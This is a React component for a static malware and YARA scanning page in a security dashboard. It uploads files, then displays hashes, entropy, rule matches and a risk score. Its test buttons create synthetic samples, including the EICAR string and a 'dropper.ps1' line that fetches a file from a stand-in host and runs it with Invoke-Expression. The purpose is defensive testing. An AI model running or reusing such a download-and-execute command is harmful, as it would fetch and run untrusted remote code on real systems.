import React, { useState } from 'react';
import { FileSearch, ShieldAlert, UploadCloud } from 'lucide-react';
import { api } from '../../services/api';
import { Badge } from '../../components/UI/Badge';
import { Button } from '../../components/UI/Button';
import { Card } from '../../components/UI/Card';
import { RiskChart } from '../../components/charts/RiskChart';
import { MiniCategoryBars, MiniDonut } from '../../components/charts/MiniCharts';

interface FileResult {
  filename: string;
  size_bytes: number;
  detected_type: string;
  entropy: number;
  hashes: { md5: string; sha256: string };
  yara_matches: Array<{ rule: string; severity: string; description: string }>;
  risk_score_100: number;
  classification: string;
  reasons: string[];
  execution_policy: string;
}

export const FileScanner: React.FC = () => {
  const [file, setFile] = useState<File | null>(null);
  const [result, setResult] = useState<FileResult | null>(null);
  const [loading, setLoading] = useState(false);

  const scanFileObj = async (targetFile: File) => {
    setLoading(true);
    try {
      const fd = new FormData();
      fd.append('file', targetFile);
      setResult(await api.post<FileResult>('/api/scanners/file', fd));
    } finally {
      setLoading(false);
    }
  };

  const handleUpload = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!file) return;
    await scanFileObj(file);
  };

  const testSyntheticFile = async (name: string, content: string) => {
    const synthetic = new File([content], name, { type: 'text/plain' });
    setFile(synthetic);
    await scanFileObj(synthetic);
  };

  return (
    <div className="space-y-6">
      <div className="soc-surface flex flex-wrap items-center justify-between gap-4 rounded-2xl border px-5 py-4 backdrop-blur-xl">
        <div className="flex items-center gap-3">
          <div className="flex h-10 w-10 items-center justify-center rounded-xl border border-white/15 bg-white/5">
            <FileSearch className="soc-accent-text h-5 w-5" />
          </div>
          <div>
            <h1 className="text-xl font-bold text-white">Static Malware &amp; YARA Sandbox</h1>
            <p className="text-xs text-slate-400">Hashes, magic bytes, Shannon entropy &amp; YARA pattern matching — never executes payloads</p>
          </div>
        </div>
        <div className="flex flex-wrap gap-2">
          <Button
            size="sm"
            variant="secondary"
            onClick={() =>
              testSyntheticFile(
                'eicar_test.txt',
                'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
              )
            }
          >
            <ShieldAlert className="h-3.5 w-3.5 text-rose-400" />
            <span>Test EICAR Signature</span>
          </Button>
          <Button
            size="sm"
            variant="secondary"
            onClick={() =>
              testSyntheticFile(
                'dropper.ps1',
                'powershell -EncodedCommand Invoke-WebRequest http://evil.xyz/p.exe | Invoke-Expression'
              )
            }
          >
            <span>Test PowerShell YARA</span>
          </Button>
        </div>
      </div>

      <div className="grid grid-cols-1 gap-3 md:grid-cols-3">
        <MiniDonut
          title="Static File Risk"
          value={result ? result.risk_score_100 : 0}
          total={100}
          subtitle={result ? result.classification : 'Upload or run test'}
          color={result && result.risk_score_100 >= 65 ? '#f43f5e' : undefined}
        />
        <MiniDonut
          title="Shannon Entropy"
          value={result ? Math.round(result.entropy * 10) : 0}
          total={80}
          subtitle={result ? `${result.entropy} / 8.0 bits` : '0.0 / 8.0 bits'}
          color="#2dd4bf"
        />
        <MiniCategoryBars
          title="Inspection Hits"
          items={[
            { label: 'YARA Rules', count: result?.yara_matches.length || 0, color: '#f43f5e' },
            { label: 'Risk Signals', count: result?.reasons.length || 0 },
          ]}
        />
      </div>

      <Card title="Upload File for Static Inspection" subtitle="Maximum 5 MB • Zero-execution inspection policy">
        <form onSubmit={handleUpload} className="space-y-4">
          <label className="flex cursor-pointer flex-col items-center justify-center rounded-2xl border border-dashed border-white/20 bg-black/35 px-6 py-8 text-center transition hover:border-white/40">
            <UploadCloud className="soc-accent-text mb-2 h-8 w-8" />
            <span className="text-sm font-medium text-white">
              {file ? `${file.name} (${file.size} bytes)` : 'Click to choose any file for safe static scan'}
            </span>
            <span className="mt-1 text-xs text-slate-400">Supports scripts, executables, PDFs, Office docs, archives</span>
            <input
              type="file"
              onChange={(e) => setFile(e.target.files?.[0] || null)}
              className="hidden"
            />
          </label>
          <Button type="submit" disabled={!file || loading}>
            {loading ? 'Inspecting Bytes & YARA...' : 'Run Static Malware Scan'}
          </Button>
        </form>

        {result && (
          <div className="mt-6 flex flex-col gap-6 rounded-2xl border border-white/10 bg-black/45 p-5 sm:flex-row">
            <RiskChart score={result.risk_score_100} label={result.detected_type} />
            <div className="flex-1 space-y-3 text-xs">
              <div className="flex flex-wrap items-center gap-2">
                <Badge label={result.classification} />
                <span className="rounded-full bg-white/10 px-2.5 py-0.5 font-mono text-[11px] text-slate-300">
                  {result.execution_policy}
                </span>
              </div>
              <div className="grid grid-cols-1 gap-2 rounded-xl bg-white/5 p-3 font-mono text-[11px] text-slate-300">
                <div>SHA256: {result.hashes.sha256}</div>
                <div>MD5: {result.hashes.md5}</div>
                <div>Entropy: {result.entropy} • Size: {result.size_bytes} bytes</div>
              </div>
              {result.yara_matches.length > 0 && (
                <div className="space-y-1">
                  <div className="font-semibold text-rose-300">YARA Rule Matches ({result.yara_matches.length})</div>
                  {result.yara_matches.map((y, idx) => (
                    <div key={idx} className="rounded-lg border border-rose-500/30 bg-rose-500/10 px-3 py-1.5">
                      <span className="font-mono font-bold text-rose-200">{y.rule}</span> — {y.description}
                    </div>
                  ))}
                </div>
              )}
              <ul className="list-disc space-y-1 pl-5 text-slate-300">
                {result.reasons.map((r, i) => <li key={i}>{r}</li>)}
              </ul>
            </div>
          </div>
        )}
      </Card>
    </div>
  );
};
